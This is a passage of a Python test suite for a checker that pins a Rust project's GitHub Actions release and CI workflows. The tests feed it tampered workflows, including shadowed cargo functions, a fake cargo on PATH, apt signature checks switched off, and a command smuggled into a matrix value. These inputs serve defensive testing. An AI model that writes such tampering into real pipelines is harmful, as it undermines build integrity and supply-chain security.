        ci = self.swap(_RT_CI, "        include:\n", "        include:\n" + leg)
        self.assertRefused("'aarch64-apple-darwin' is checked by both ci.yml's release-targets-run and", ci)

    def test_missing_manual_workflow_refused(self) -> None:
        self.assertRefused(".github/workflows/release-targets.yml is missing", manual=None)
        head, _, _ = _RT_MANUAL.partition("  release-targets-native:\n")
        self.assertRefused("release-targets.yml has no job 'release-targets-native'", manual=head)

    def test_manual_native_job_pinned_like_ci(self) -> None:
        manual = _RT_MANUAL.replace("cargo check --release --locked --features wasi_run --target", "cargo build --release --locked --features wasi_run --target", 1)
        self.assertNotEqual(manual, _RT_MANUAL)
        self.assertRefused("release-targets.yml job 'release-targets-native' step 3.run is", manual=manual)
        manual = self.swap(_RT_MANUAL, "on: workflow_dispatch\n", "on: workflow_dispatch\nenv:\n  RUSTFLAGS: --cfg broken\n")
        self.assertRefused("release-targets.yml workflow env has keys ['RUSTFLAGS']", manual=manual)
        manual = self.swap(_RT_MANUAL, "  release-targets-native:\n", "  release-targets-native:\n    continue-on-error: true\n")
        self.assertRefused("release-targets.yml job 'release-targets-native' has a job `continue-on-error`", manual=manual)

    def test_target_only_in_ci_refused(self) -> None:
        release = self.swap(
            _RT_RELEASE,
            "          - os: macos-latest\n            artifact: ipe-darwin-arm64\n            target: aarch64-apple-darwin\n"
            "            ext: ''\n",
            "",
        )
        self.assertRefused("which release.yml does not build", release=release)

    def test_different_os_for_the_same_target_refused(self) -> None:
        manual = self.swap(_RT_MANUAL, "os: macos-latest", "os: macos-15-intel")
        self.assertRefused("runs on 'macos-15-intel' in release-targets.yml but 'macos-latest' in release.yml", manual=manual)
        ci = self.swap(_RT_CI, "os: ubuntu-latest", "os: ubuntu-24.04")
        self.assertRefused("runs on 'ubuntu-24.04' in ci.yml but 'ubuntu-latest' in release.yml", ci)

    def test_cargo_line_drift_refused(self) -> None:
        for old, new in (
            ("--release --locked", "--locked"),
            ("--release --locked", "--release"),
            ("--release --locked", "--release --locked --features wasi_run"),
            (" --features wasi_run", " --features signing"),
            # The package-qualified spelling cargo binds to `ipe`'s dev edge.
            (" --features wasi_run", " --features ipe/wasi_run"),
            (" -p ipe -p ipe-ffi-inspector", " -p ipe"),
            ("--release --locked --features", "--release --locked --offline --features"),
            ("cargo check --release", "cargo  check --release"),
            ("cargo check --release", "cargo +nightly check --release"),
        ):
            with self.subTest(change=new):
                self.assertRefused("ci.yml job 'release-targets-run' step 3.run is", self.swap(_RT_CI, old, new))

    def test_release_dropping_locked_is_refused(self) -> None:
        release = self.swap(_RT_RELEASE, "cargo build --release --locked --features", "cargo build --release --features")
        self.assertRefused("release.yml job 'build' step 3.run is", release=release)
        self.assertRefused("release.yml job 'build-freebsd' step 2.with.run is", release=release)

    def test_release_builds_must_ship_the_feature(self) -> None:
        # Dropped from both workflows alike: still equal, still refused.
        ci = _RT_CI.replace(" --features wasi_run", "")
        release = _RT_RELEASE.replace(" --features wasi_run", "")
        self.assertRefused("release.yml job 'build' step 3.run is", ci, release)
        self.assertRefused("release.yml job 'build-freebsd' step 2.with.run is", ci, release)
        # The `=` spelling is another line than the pinned one.
        ci = _RT_CI.replace(" --features wasi_run", " --features=wasi_run")
        release = _RT_RELEASE.replace(" --features wasi_run", " --features=wasi_run")
        self.assertRefused("release.yml job 'build' step 3.run is", ci, release)

    def test_the_pinned_feature_and_packages_are_release_build_s(self) -> None:
        # Check 23 reads the one copy check 28 and the scope proof read too.
        import release_build

        self.assertIs(verify_manifest.RELEASE_FEATURE, release_build.RELEASE_FEATURE)
        self.assertEqual(verify_manifest._RELEASE_PACKAGES, "-p ipe -p ipe-ffi-inspector")
        self.assertEqual(release_build.package_args(), "-p ipe -p ipe-ffi-inspector")

    def test_ci_must_check_not_build(self) -> None:
        ci = self.swap(_RT_CI, "cargo check --release --locked --features", "cargo build --release --locked --features")
        self.assertRefused("ci.yml job 'release-targets-run' step 3.run is", ci)
        manual = self.swap(_RT_MANUAL, "cargo check --release --locked --features", "cargo build --release --locked --features")
        self.assertRefused("release-targets.yml job 'release-targets-freebsd' step 2.with.run is", manual=manual)

    def test_apt_source_allowlist_drift_refused(self) -> None:
        # apt reads only the Ubuntu source files with signatures checked; a
        # whole-system source read, a widened allowlist, or an off switch for
        # signature checks or update errors is a drift from the pinned text.
        opts = ' -o "Dir::Etc::sourcelist=$sources_dir/sources.list" -o "Dir::Etc::sourceparts=$sources_dir/parts"'
        for old, new in (
            (opts, ""),
            ('-o "Dir::Etc::sourceparts=$sources_dir/parts"', "-o Dir::Etc::sourceparts=/etc/apt/sources.list.d"),
            ('ln -s -- "$part_list" "$sources_dir/parts/ubuntu.sources"', 'ln -s -- /etc/apt/sources.list.d/* "$sources_dir/parts/"'),
            ("part_list=/etc/apt/sources.list.d/ubuntu.sources", "part_list=/etc/apt/sources.list.d/microsoft-prod.list"),
            ("-o APT::Get::List-Cleanup=false)", "-o APT::Get::List-Cleanup=false -o Acquire::AllowInsecureRepositories=true)"),
            ("-o APT::Get::List-Cleanup=false)", "-o APT::Get::List-Cleanup=false -o APT::Get::AllowUnauthenticated=true)"),
            ('install_flags=(-y)', 'install_flags=(-y --allow-unauthenticated)'),
            ('apt-get "${apt_opts[@]}" update || failed="$stage"', 'apt-get "${apt_opts[@]}" --allow-insecure-repositories update || failed="$stage"'),
            ('apt-get "${apt_opts[@]}" update || failed="$stage"', 'apt-get "${apt_opts[@]}" update || true'),
            ('    exit 1\n        fi\n        if [[ -n "$APT_ARCHIVES" ]]; then', '    true\n        fi\n        if [[ -n "$APT_ARCHIVES" ]]; then'),
        ):
            with self.subTest(apt=new):
                self.assertRefused(self._APT_PINNED, apt=self.swap(_RT_APT, old, new))

    def test_toolchain_or_musl_drift_refused(self) -> None:
        self.assertRefused(
            "ci.yml job 'release-targets-run' step 2.with.target is",
            self.swap(_RT_CI, "          target: ${{ matrix.target }}\n", "          target: x86_64-unknown-linux-musl\n"),
        )
        toolchain = self.swap(_RT_TOOLCHAIN, "packages: musl-tools", "packages: musl-dev")
        self.assertRefused("release-target-toolchain' step 2.with.packages is", toolchain=toolchain)
        toolchain = self.swap(_RT_TOOLCHAIN, "packages: musl-tools", "packages: musl-tools\n        no-install-recommends: \"true\"")
        self.assertRefused("release-target-toolchain' step 2.with has keys", toolchain=toolchain)
        for old, new in (
            ("configure) sudo timeout -k 30 \"$left\" dpkg --configure -a", "configure) true"),
            ('update) sudo timeout -k 30 "$left" apt-get "${apt_opts[@]}" update', 'update) sudo apt-get "${apt_opts[@]}" update'),
            ('install) sudo timeout -k 30 "$left" apt-get', 'install) sudo timeout "$left" apt-get'),
            ("            if ((repointed == 0)); then\n", "            if false; then\n"),
            ("for stage in configure update verify install; do", "for stage in configure update install; do"),
            ('-o Acquire::ForceHash=SHA256 ', ''),
            ('"${actual%% *}" == "$digest"', '-n "$actual"'),
            ('    exit 1\n            fi\n            if ((left > 360))', '    break\n            fi\n            if ((left > 360))'),
            ("for attempt in 1 2 3; do", "for attempt in 1; do"),
            ('mirrors=("" archive.ubuntu.com mirrors.edge.kernel.org)', 'mirrors=("" mirror.invalid mirrors.edge.kernel.org)'),
            ("deadline=$((SECONDS + 900))", "deadline=$((SECONDS + 9000))"),
            ("              left=360\n", "              left=3600\n"),
        ):
            with self.subTest(apt=new):
                self.assertRefused(self._APT_PINNED, apt=self.swap(_RT_APT, old, new))
        default = self.swap(_RT_APT, '    default: "false"\n', '    default: "true"\n')
        self.assertRefused("apt-install' inputs (descriptions aside).no-install-recommends.default is", apt=default)
        env = self.swap(_RT_APT, "APT_PACKAGES: ${{ inputs.packages }}", "APT_PACKAGES: ${{ inputs.packages }} ${{ github.head_ref }}")
        self.assertRefused("apt-install' step 1.env.APT_PACKAGES is", apt=env)
        toolchain = self.swap(_RT_TOOLCHAIN, self._MUSL_IF, "true")
        self.assertRefused("release-target-toolchain' step 2.if is", toolchain=toolchain)
        toolchain = self.swap(_RT_TOOLCHAIN, "targets: ${{ inputs.target }}", "targets: x86_64-unknown-linux-musl")
        self.assertRefused("release-target-toolchain' step 1.with.targets is", toolchain=toolchain)

    def test_expected_artifact_missing_refused(self) -> None:
        release = self.swap(_RT_RELEASE, 'expected="ipe-linux-x64 ipe-darwin-arm64 ipe-freebsd-x64"', 'expected="ipe-linux-x64 ipe-freebsd-x64"')
        self.assertRefused("publishes 'ipe-darwin-arm64' but its completeness gate does not expect it", release=release)

    def test_expected_artifact_nobody_publishes_refused(self) -> None:
        release = self.swap(_RT_RELEASE, 'ipe-freebsd-x64"\n', 'ipe-freebsd-x64 ipe-haiku-x64"\n')
        self.assertRefused("expects 'ipe-haiku-x64', which no job publishes", release=release)

    def test_missing_freebsd_leg_refused(self) -> None:
        head, _, _ = _RT_MANUAL.partition("  release-targets-freebsd:\n")
        self.assertRefused("release-targets.yml has no job 'release-targets-freebsd'", manual=head)

    def test_dependency_cache_refused(self) -> None:
        # The shared step caches nothing on any side: a caller input or a
        # cache step in the action is outside the pin.
        self.assertRefused(
            "ci.yml job 'release-targets-run' step 2.with has keys",
            ci=self.swap(_RT_CI, "          target: ${{ matrix.target }}\n", '          target: ${{ matrix.target }}\n          dependency-cache: "true"\n'),
        )
        cache_step = (
            "    - uses: Swatinem/rust-cache@d1527c8f67ef9af357290475d4af4b0fab8f12e0\n"
            "      with:\n"
            "        prefix-key: v1-rust-bd5062e2\n"
            "        save-if: ${{ github.ref == 'refs/heads/main' }}\n"
        )
        toolchain = self.swap(_RT_TOOLCHAIN, "    - name: Install musl toolchain (linux)\n", cache_step + "    - name: Install musl toolchain (linux)\n")
        self.assertRefused("release-target-toolchain' has 3 steps where its pin has 2", toolchain=toolchain)
        inputs = self.swap(_RT_TOOLCHAIN, "    required: true\n", "    required: true\n  dependency-cache:\n    required: true\n")
        self.assertRefused("release-target-toolchain' inputs (descriptions aside) has keys", toolchain=inputs)

    def test_freebsd_prelude_drift_refused(self) -> None:
        self.assertRefused(
            "release-targets.yml job 'release-targets-freebsd' step 2.with.prepare is",
            manual=self.swap(_RT_MANUAL, "pkg install -y rust", "pkg install -y rust-nightly"),
        )
        self.assertRefused(
            "release-targets.yml job 'release-targets-freebsd' step 2.with.disable-cache is",
            manual=self.swap(_RT_MANUAL, 'disable-cache: "true"', "disable-cache: ${{ github.ref != 'refs/heads/main' }}"),
        )
        self.assertRefused(
            "release-targets.yml job 'release-targets-freebsd' step 2.with has keys",
            manual=self.swap(_RT_MANUAL, '          disable-cache: "true"\n', ""),
        )
        self.assertRefused(
            "release-targets.yml job 'release-targets-freebsd' step 2.with has keys",
            manual=self.swap(_RT_MANUAL, "          prepare: pkg install -y rust\n", "          usesh: true\n          prepare: pkg install -y rust\n"),
        )
        self.assertRefused(
            "FreeBSD VM action",
            manual=self.swap(_RT_MANUAL, "freebsd-vm@0000000000000000000000000000000000000000", "freebsd-vm@1111111111111111111111111111111111111111"),
        )
        self.assertRefused(
            "release-targets.yml job 'release-targets-freebsd' step 2.uses is",
            manual=self.swap(_RT_MANUAL, "vmactions/freebsd-vm@", "VMActions/freebsd-vm@"),
        )

    def test_freebsd_cargo_drift_refused(self) -> None:
        for old, new in (("--release --locked --features", "--release --features"), (" -p ipe-ffi-inspector\n", "\n")):
            with self.subTest(change=new):
                manual = _RT_MANUAL.rsplit(old, 1)
                self.assertRefused("release-targets.yml job 'release-targets-freebsd' step 2.with.run is", manual=new.join(manual))

    def test_conditional_ci_cargo_step_refused(self) -> None:
        masks = ("if: github.event_name == 'workflow_dispatch'", "continue-on-error: true")
        for mask in masks:
            with self.subTest(job="native", mask=mask):
                ci = self.swap(_RT_CI, "        shell: bash\n", f"        {mask}\n        shell: bash\n")
                self.assertRefused("ci.yml job 'release-targets-run' step 3 has keys", ci)
            with self.subTest(job="freebsd", mask=mask):
                manual = self.swap(
                    _RT_MANUAL, "      - uses: vmactions/freebsd-vm@", f"      - {mask}\n        uses: vmactions/freebsd-vm@"
                )
                self.assertRefused("release-targets.yml job 'release-targets-freebsd' step 2 has keys", manual=manual)
        with self.subTest(job="release-targets-run", mask="job continue-on-error"):
            ci = self.swap(_RT_CI, "  release-targets-run:\n", "  release-targets-run:\n    continue-on-error: true\n")
            self.assertRefused("ci.yml job 'release-targets-run' has a job `continue-on-error`", ci)
        for job in ("release-targets-native", "release-targets-freebsd"):
            with self.subTest(job=job, mask="job continue-on-error"):
                manual = self.swap(_RT_MANUAL, f"  {job}:\n", f"  {job}:\n    continue-on-error: true\n")
                self.assertRefused(f"release-targets.yml job '{job}' has a job `continue-on-error`", manual=manual)

    def test_runs_on_drift_refused(self) -> None:
        ci = self.swap(_RT_CI, "    runs-on: ${{ matrix.os }}\n", "    runs-on: ubuntu-latest\n")
        self.assertRefused("ci.yml job 'release-targets-run' runs on 'ubuntu-latest'; it must be exactly", ci)
        manual = self.swap(_RT_MANUAL, "  release-targets-freebsd:\n    runs-on: ubuntu-latest\n", "  release-targets-freebsd:\n    runs-on: ubuntu-22.04\n")
        self.assertRefused("release-targets.yml job 'release-targets-freebsd' runs on 'ubuntu-22.04'; it must be exactly", manual=manual)
        ci = self.swap(_RT_CI, "    runs-on: ${{ matrix.os }}\n", "    runs-on: ${{ matrix.os }}\n    env:\n      RUSTFLAGS: -Copt-level=0\n")
        self.assertRefused("ci.yml job 'release-targets-run' has a job `env`", ci)

    def test_cargo_step_shell_or_target_drift_refused(self) -> None:
        ci = self.swap(_RT_CI, "        shell: bash\n        env:", "        shell: pwsh\n        env:")
        self.assertRefused("ci.yml job 'release-targets-run' step 3.shell is 'pwsh'", ci)
        self.assertRefused(
            "ci.yml job 'release-targets-run' step 3.env.TARGET is 'x86_64-unknown-linux-musl'",
            self.swap(_RT_CI, "          TARGET: ${{ matrix.target }}\n", "          TARGET: x86_64-unknown-linux-musl\n"),
        )
        self.assertRefused(
            "ci.yml job 'release-targets-run' step 3 has keys",
            self.swap(_RT_CI, "        shell: bash\n", "        shell: bash\n        working-directory: src\n"),
        )

    def test_extra_ci_step_refused(self) -> None:
        fake = "      - run: echo /tmp/fake-cargo >> \"$GITHUB_PATH\"\n"
        ci = self.swap(_RT_CI, "      - uses: ./.github/actions/release-target-toolchain\n", fake + "      - uses: ./.github/actions/release-target-toolchain\n")
        self.assertRefused("ci.yml job 'release-targets-run' has 4 steps", ci)
        self.assertRefused("ci.yml job 'release-targets-run' step 2 has keys", ci)
        manual = _RT_MANUAL + "      - shell: bash\n        run: echo after\n"
        self.assertRefused("release-targets.yml job 'release-targets-freebsd' has 3 steps", manual=manual)
        vm = "      - run: echo '[build]' > .cargo/config.toml\n      - uses: vmactions/freebsd-vm@"
        manual = self.swap(_RT_MANUAL, "      - uses: vmactions/freebsd-vm@", vm)
        self.assertRefused("release-targets.yml job 'release-targets-freebsd' has 3 steps", manual=manual)
        self.assertRefused("release-targets.yml job 'release-targets-freebsd' step 2 has keys", manual=manual)
        ci = _RT_CI + "      - shell: bash\n        run: echo after\n"
        self.assertRefused("ci.yml job 'release-targets-run' has 4 steps", ci)
        native = self.swap(_RT_CI, "      - name: Check ipe", "      - shell: bash\n        run: echo after\n      - name: Check ipe")
        self.assertRefused("ci.yml job 'release-targets-run' has 4 steps", native)

    def test_ci_step_differing_from_release_refused(self) -> None:
        shared = "      - uses: ./.github/actions/release-target-toolchain\n"
        for extra in ("continue-on-error: true", "if: false", "env:\n          RUSTFLAGS: --cfg broken"):
            with self.subTest(extra=extra):
                ci = self.swap(_RT_CI, shared, shared + f"        {extra}\n")
                self.assertRefused("ci.yml job 'release-targets-run' step 2 has keys", ci)
        ci = self.swap(_RT_CI, "        with:\n          target: ${{ matrix.target }}\n", "        with:\n          target: ${{ matrix.target }}\n          extra: x\n")
        self.assertRefused("ci.yml job 'release-targets-run' step 2.with has keys", ci)

    def test_checkout_of_another_commit_refused(self) -> None:
        checkout = "      - uses: actions/checkout@0000000000000000000000000000000000000000\n"
        pinned = checkout + "        with:\n          ref: 0123abc\n"
        self.assertRefused("ci.yml job 'release-targets-run' step 1 has keys", _RT_CI.replace(checkout, pinned, 1))
        moving = self.swap(_RT_CI, "actions/checkout@0000000000000000000000000000000000000000", "actions/checkout@v7")
        self.assertRefused("ci.yml job 'release-targets-run' step 1.uses is 'actions/checkout@v7'", moving)

    def test_cargo_step_extra_line_refused(self) -> None:
        for line in ("cargo() { :; }", "export RUSTFLAGS=-Cx", "alias cargo=true"):
            with self.subTest(line=line):
                native = self.swap(_RT_CI, self._CI_CARGO_RUN, f"        run: |\n          {line}\n          cargo check --release")
                self.assertRefused("ci.yml job 'release-targets-run' step 3.run is", native)
                bsd = self.swap(_RT_MANUAL, self._CI_VM_RUN, f"          run: |\n            {line}\n            cargo check")
                self.assertRefused("release-targets.yml job 'release-targets-freebsd' step 2.with.run is", manual=bsd)
        native = self.swap(_RT_CI, "-p ipe -p ipe-ffi-inspector\n", "-p ipe -p ipe-ffi-inspector; true\n")
        self.assertRefused("ci.yml job 'release-targets-run' step 3.run is", native)

    def test_cargo_step_env_beyond_release_refused(self) -> None:
        ci = self.swap(_RT_CI, "          TARGET: ${{ matrix.target }}\n        run: cargo", "          TARGET: ${{ matrix.target }}\n          RUSTC_WRAPPER: /tmp/w\n        run: cargo")
        self.assertRefused("ci.yml job 'release-targets-run' step 3.env has keys", ci)

    def test_vm_input_drift_refused(self) -> None:
        manual = self.swap(_RT_MANUAL, "          prepare: pkg install -y rust\n", "          release: '13.2'\n          prepare: pkg install -y rust\n")
        self.assertRefused("release-targets.yml job 'release-targets-freebsd' step 2.with has keys", manual=manual)

    def test_job_key_drift_refused(self) -> None:
        for key in ("services:\n      cache:\n        image: x", "permissions:\n      contents: write", "defaults:\n      run:\n        shell: sh"):
            with self.subTest(key=key):
                ci = self.swap(_RT_CI, "  release-targets-run:\n", f"  release-targets-run:\n    {key}\n")
                self.assertRefused(f"ci.yml job 'release-targets-run' has a job `{key.split(':')[0]}`", ci)

    def test_non_literal_matrix_refused(self) -> None:
        ci = self.swap(_RT_CI, "        include:\n", "        extra: [1]\n        include:\n")
        self.assertRefused("a matrix of only an `include` list", ci)

    # The cargo command's whole static context: the workflow, the job and the
    # step around it are pinned, with only `ALLOWED_ENV_DIFFERENCES` apart.

    def test_release_line_before_cargo_line_refused(self) -> None:
        for before in ("cd sub", "export RUSTFLAGS='--cfg broken'"):
            with self.subTest(job="native", line=before):
                release = self.swap(
                    _RT_RELEASE, self._REL_CARGO_RUN, f"        run: |\n          {before}\n          cargo build --release"
                )
                self.assertRefused("release.yml job 'build' step 3.run is", release=release)
            with self.subTest(job="freebsd", line=before):
                release = self.swap(_RT_RELEASE, self._REL_VM_RUN, f"          run: |\n            {before}\n            cargo build")
                self.assertRefused("release.yml job 'build-freebsd' step 2.with.run is", release=release)

    def test_release_only_cargo_step_env_refused(self) -> None:
        anchor = "          TARGET: ${{ matrix.target }}\n        run: cargo"
        for key in ("RUSTFLAGS: --cfg broken", "CARGO_BUILD_TARGET_DIR: /tmp/t", "RUSTC_BOOTSTRAP: '1'", "EXT: ${{ matrix.ext }}"):
            with self.subTest(key=key):
                release = self.swap(_RT_RELEASE, anchor, f"          TARGET: ${{{{ matrix.target }}}}\n          {key}\n        run: cargo")
                self.assertRefused("release.yml job 'build' step 3.env has keys", release=release)
        release = self.swap(
            _RT_RELEASE,
            "        env:\n          TARGET: ${{ matrix.target }}\n        run: cargo",
            "        env: ${{ fromJSON(vars.BUILD_ENV) }}\n        run: cargo",
        )
        self.assertRefused("release.yml job 'build' step 3.env is '${{ fromJSON(vars.BUILD_ENV) }}', which is not a mapping", release=release)

    def test_workflow_env_and_defaults_compared(self) -> None:
        release = self.swap(_RT_RELEASE, "on: workflow_dispatch\n", "on: workflow_dispatch\nenv:\n  RUSTFLAGS: --cfg broken\n")
        self.assertRefused("release.yml workflow env has keys ['RUSTFLAGS'] (extra ['RUSTFLAGS']", release=release)
        ci = self.swap(_RT_CI, "  CARGO_INCREMENTAL: '0'\n", "  CARGO_INCREMENTAL: '0'\n  RUSTFLAGS: --cfg broken\n")
        self.assertRefused("ci.yml workflow env has keys", ci)
        release = self.swap(
            _RT_RELEASE, "on: workflow_dispatch\n", "on: workflow_dispatch\ndefaults:\n  run:\n    working-directory: sub\n"
        )
        self.assertRefused("release.yml has a workflow `defaults`", release=release)
        release = self.swap(_RT_RELEASE, "on: workflow_dispatch\n", "on: workflow_dispatch\nenv: ${{ vars.E }}\n")
        self.assertRefused("release.yml workflow env is '${{ vars.E }}', which is not a mapping", release=release)

    def test_allowed_env_differences_are_closed(self) -> None:
        allowed = {(a.side.value, a.key, a.value) for a in verify_manifest.ALLOWED_ENV_DIFFERENCES}
        self.assertEqual(
            allowed,
            {
                ("ci.yml", "CARGO_TERM_COLOR", "always"),
                ("ci.yml", "CARGO_INCREMENTAL", "0"),
            },
        )
        # An allowed key at another value, at another level, or on the other side.
        self.assertRefused(
            "ci.yml workflow env.CARGO_INCREMENTAL is '1', which must be exactly '0'",
            self.swap(_RT_CI, "CARGO_INCREMENTAL: '0'", "CARGO_INCREMENTAL: '1'"),
        )
        ci = self.swap(_RT_CI, "  CARGO_TERM_COLOR: always\n", "")
        ci = self.swap(ci, "    runs-on: ${{ matrix.os }}\n", "    runs-on: ${{ matrix.os }}\n    env:\n      CARGO_TERM_COLOR: always\n")
        self.assertRefused("ci.yml job 'release-targets-run' has a job `env`", ci)
        release = self.swap(_RT_RELEASE, "on: workflow_dispatch\n", "on: workflow_dispatch\nenv:\n  CARGO_INCREMENTAL: '0'\n")
        self.assertRefused("release.yml workflow env has keys ['CARGO_INCREMENTAL']", release=release)
        # A stale entry is refused.
        self.assertRefused("missing ['CARGO_TERM_COLOR']", self.swap(_RT_CI, "  CARGO_TERM_COLOR: always\n", ""))
        # The name of an allowed difference is read nowhere before the cargo command.
        self.assertRefused(self._APT_PINNED, apt=self.apt_first('test -z "$CARGO_INCREMENTAL" || true'))
        ci = self.swap(_RT_CI, '--target "$TARGET"', '--target "$TARGET$EXT"')
        release = self.swap(_RT_RELEASE, '--target "$TARGET" -p', '--target "$TARGET$EXT" -p')
        self.assertRefused("ci.yml job 'release-targets-run' step 3.run is", ci, release)
        self.assertRefused("release.yml job 'build' step 3.run is", ci, release)

    def test_matrix_value_read_by_mirrored_step_refused(self) -> None:
        env_write = '      - run: echo "RUSTFLAGS=${{ matrix.flags }}" >> "$GITHUB_ENV"\n'
        ci, release = self.before_cargo(env_write)
        release = self.swap(release, "            target: x86_64-unknown-linux-musl\n            ext: ''\n", "            target: x86_64-unknown-linux-musl\n            ext: ''\n            flags: --cfg broken\n")
        self.assertRefused("release.yml job 'build' step 3", ci, release)
        self.assertRefused("release.yml job 'build': a matrix leg must hold exactly", ci, release)
        for target in ("${{ toJSON(matrix) }}", "${{ matrix['target'] }}", "${{ matrix.flags }}"):
            with self.subTest(target=target):
                both = ("          target: ${{ matrix.target }}\n", f"          target: {target}\n")
                self.assertRefused("ci.yml job 'release-targets-run' step 2.with.target is", self.swap(_RT_CI, *both))
                self.assertRefused("release.yml job 'build' step 2.with.target is", release=self.swap(_RT_RELEASE, *both))

    def test_context_expression_in_mirrored_region_refused(self) -> None:
        cond = self._MUSL_IF
        for new in (
            f"{cond} && github.event_name == 'workflow_dispatch'",
            f"{cond} && always()",
            f"{cond} && runner.os == 'Linux'",
            f"{cond} && hashFiles('x') != ''",
        ):
            with self.subTest(expr=new):
                self.assertRefused("release-target-toolchain' step 2.if is", toolchain=self.swap(_RT_TOOLCHAIN, cond, new))
        ref = ("          target: ${{ matrix.target }}\n", "          target: ${{ github.ref_name }}\n")
        self.assertRefused("release.yml job 'build' step 2.with.target is", release=self.swap(_RT_RELEASE, *ref))
        self.assertRefused(self._APT_PINNED, apt=self.apt_first('test "$GITHUB_EVENT_NAME" = x || true'))

    def test_local_action_context_read_refused(self) -> None:
        action = self.swap(_RT_ACTION, "targets: ${{ inputs.targets }}", "targets: ${{ github.event_name == 'release' && 'x' || inputs.targets }}")
        self.assertRefused("rust-toolchain-pinned' step 2.with.targets is", action=action)
        for absent in ("action", "toolchain", "apt"):
            with self.subTest(absent=absent):
                errors = self.errors(**{absent: None})
                self.assertTrue(any("has no single action.yml" in e for e in errors), errors)

    # A value spliced into the pinned region is refused by its pin or its
    # grammar before any scan reads it.

    _MUSL_LEG = "            target: x86_64-unknown-linux-musl\n"

    def with_leg_key(self, line: str) -> tuple[str, str]:
        leg = self._MUSL_LEG + f"            {line}\n"
        return self.swap(_RT_CI, self._MUSL_LEG, leg), self.swap(_RT_RELEASE, self._MUSL_LEG, leg)

    def test_matrix_value_scanned_as_cargo_step_text(self) -> None:
        for value, needle in (
            ("${{ github.event_name == 'release' && 'x' || 'y' }}", "outside the runner-label and target-triple grammar"),
            ("x86_64-$GITHUB_REF_NAME", "outside the runner-label and target-triple grammar"),
            ("'x86_64 linux'", "outside the runner-label and target-triple grammar"),
            ("'x;git checkout main'", "outside the runner-label and target-triple grammar"),
            ("[--cfg, broken]", "each a literal string"),
        ):
            with self.subTest(value=value):
                leg = ("            target: x86_64-unknown-linux-musl\n", f"            target: {value}\n")
                ci, release = self.swap(_RT_CI, *leg), self.swap(_RT_RELEASE, *leg)
                self.assertRefused(f"ci.yml job 'release-targets-run': {'a matrix leg' if 'literal' in needle else 'matrix leg'}", ci, release)
                self.assertRefused(needle, ci, release)
        ci, release = self.with_leg_key("flags: --cfg broken")
        self.assertRefused("a matrix leg must hold exactly ['os', 'target']", ci, release)
        release = self.swap(_RT_RELEASE, "            ext: ''\n", "            ext: '$EXT'\n")
        self.assertRefused("outside the runner-label and target-triple grammar", release=release)

    def test_name_spliced_across_an_expression_refused(self) -> None:
        guard = 'test -z "{}" || true'
        for text in ("$${{ matrix.part }}_REF", "$GITHUB${{ matrix.part }}", "$${{ format('{0}_REF', 'GITHUB') }}"):
            with self.subTest(text=text):
                self.assertRefused(self._APT_PINNED, apt=self.apt_first(guard.format(text)))
        ci, release = self.with_leg_key("part: GITHUB")
        self.assertRefused("a matrix leg must hold exactly", ci, release)

    def test_actions_runner_variable_refused(self) -> None:
        self.assertRefused(self._APT_PINNED, apt=self.apt_first('test -z "$ACTIONS_ID_TOKEN_REQUEST_URL" || true'))

    def test_local_action_defaults_and_run_read_no_unscanned_value(self) -> None:
        defaults = self.swap(_RT_ACTION, '    required: false\n    default: ""\n\nruns:', '    required: false\n    default: ${{ github.ref_name }}\n\nruns:')
        self.assertRefused("rust-toolchain-pinned' inputs (descriptions aside).targets.default is", action=defaults)
        spliced = _RT_ACTION + "    - shell: bash\n      run: echo ${{ steps.channel.outputs.channel }}\n"
        self.assertRefused("rust-toolchain-pinned' has 5 steps where its pin has 4", action=spliced)
        default = self.swap(_RT_TOOLCHAIN, "    required: true\n", "    required: true\n    default: x86_64-unknown-linux-musl\n")
        self.assertRefused("release-target-toolchain' inputs (descriptions aside).target has keys", toolchain=default)
        top = _RT_TOOLCHAIN + "outputs:\n  x:\n    value: y\n"
        self.assertRefused("release-target-toolchain' has a top-level `outputs`", toolchain=top)

    def test_freebsd_strategy_refused(self) -> None:
        strategy = "    strategy:\n      matrix:\n        include:\n          - flags: x\n"
        manual = _RT_MANUAL.replace("  release-targets-freebsd:\n", "  release-targets-freebsd:\n" + strategy, 1)
        release = _RT_RELEASE.replace("  build-freebsd:\n", "  build-freebsd:\n" + strategy, 1)
        self.assertNotEqual(manual, _RT_MANUAL)
        self.assertNotEqual(release, _RT_RELEASE)
        self.assertRefused("release-targets.yml job 'release-targets-freebsd' has a job `strategy`", release=release, manual=manual)
        self.assertRefused("release.yml job 'build-freebsd' has a job `strategy`", release=release, manual=manual)

    # GitHub reads each scalar as YAML 1.2 does and hands a step its own text
    # of it; the checker compares the loaded value, so the type is part of it.

    def test_env_values_equal_only_as_typed_text(self) -> None:
        for line, needle in (
            ("CARGO_INCREMENTAL: 0", "ci.yml workflow env.CARGO_INCREMENTAL is 0, which must be exactly '0'"),
            ("CARGO_INCREMENTAL: 0x0", "spell it as YAML 1.2 does"),
            ("CARGO_INCREMENTAL: no", "spell it as YAML 1.2 does"),
            ("CARGO_INCREMENTAL: false", "ci.yml workflow env.CARGO_INCREMENTAL is False, which must be exactly '0'"),
        ):
            with self.subTest(line=line):
                self.assertRefused(needle, self.swap(_RT_CI, "  CARGO_INCREMENTAL: '0'\n", f"  {line}\n"))
        for line in ('CARGO_INCREMENTAL: "0"', "CARGO_INCREMENTAL: '0'"):
            with self.subTest(line=line):
                self.assertEqual(self.errors(self.swap(_RT_CI, "  CARGO_INCREMENTAL: '0'\n", f"  {line}\n")), [])
        fail_fast = self.swap(_RT_CI, "fail-fast: false", "fail-fast: 'false'")
        self.assertRefused("a boolean `fail-fast`", fail_fast)

    def test_matrix_values_equal_only_as_typed_text(self) -> None:
        for value, needle in (
            ("1", "each a literal string"),
            ("true", "each a literal string"),
            ("0x2", "spell it as YAML 1.2 does"),
        ):
            with self.subTest(value=value):
                leg = ("            target: x86_64-unknown-linux-musl\n", f"            target: {value}\n")
                self.assertRefused(needle, self.swap(_RT_CI, *leg), self.swap(_RT_RELEASE, *leg))

    def test_line_continuation_joins_a_runner_name(self) -> None:
        # Before the cargo command no continuation can be written at all.
        for text in ('$GITHUB\\\n_REF_NAME', '$GIT\\\nHUB_REF', '$GITHUB`\n_REF_NAME'):
            with self.subTest(text=text):
                apt = self.apt_first('echo "RUSTFLAGS=--cfg ' + text + '" >> "$GITHUB_ENV"')
                self.assertRefused(self._APT_PINNED, apt=apt)
        # After it, the tail scan joins continuations before it names a program.
        for split in ("CAR\\\n            GO build", "car\\\r\n            go build"):
            with self.subTest(split=split):
                release = self.swap(
                    _RT_RELEASE, "            cp target/release/ipe dist/ipe\n", f"            cp target/release/ipe dist/ipe\n            {split}\n"
                )
